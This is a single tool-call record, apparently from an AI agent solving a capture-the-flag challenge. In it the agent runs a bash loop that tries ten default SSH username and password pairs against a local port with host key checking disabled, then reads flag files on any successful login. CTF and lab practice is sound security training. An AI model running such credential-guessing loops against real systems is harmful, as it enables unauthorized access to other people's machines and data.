# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,5,255","command":"for c in 'root:root' 'root:toor' 'ctf:ctf' 'admin:admin' 'user:user' 'test:test' 'flag:flag' 'root:password' 'root:123456' 'ctf:ctf123'; do u=${c%%:*}; p=${c#*:}; out=$(timeout 8 sshpass -p \"$p\" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 \"$u@127.0.0.1\" -p 32840 'id; cat /flag* /root/flag* 2\u003e/dev/null' 2\u003e\u00261); rc=$?; echo \"== $c rc=$rc\"; echo \"$out\" | tail -3; done","timeout":120},"identifier":"try_ssh_creds"}
```

